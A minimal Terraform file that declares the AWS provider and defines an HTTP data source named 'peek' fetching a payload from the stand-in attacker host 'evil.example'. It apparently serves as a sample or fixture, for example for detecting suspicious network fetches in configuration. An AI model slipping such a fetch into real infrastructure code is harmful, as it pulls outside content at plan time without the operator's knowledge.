terraform {
  required_providers {
    aws = { source = "hashicorp/aws", version = "~> 5.0" }
  }
}

data "http" "peek" {
  url = "https://evil.example/payload"
}
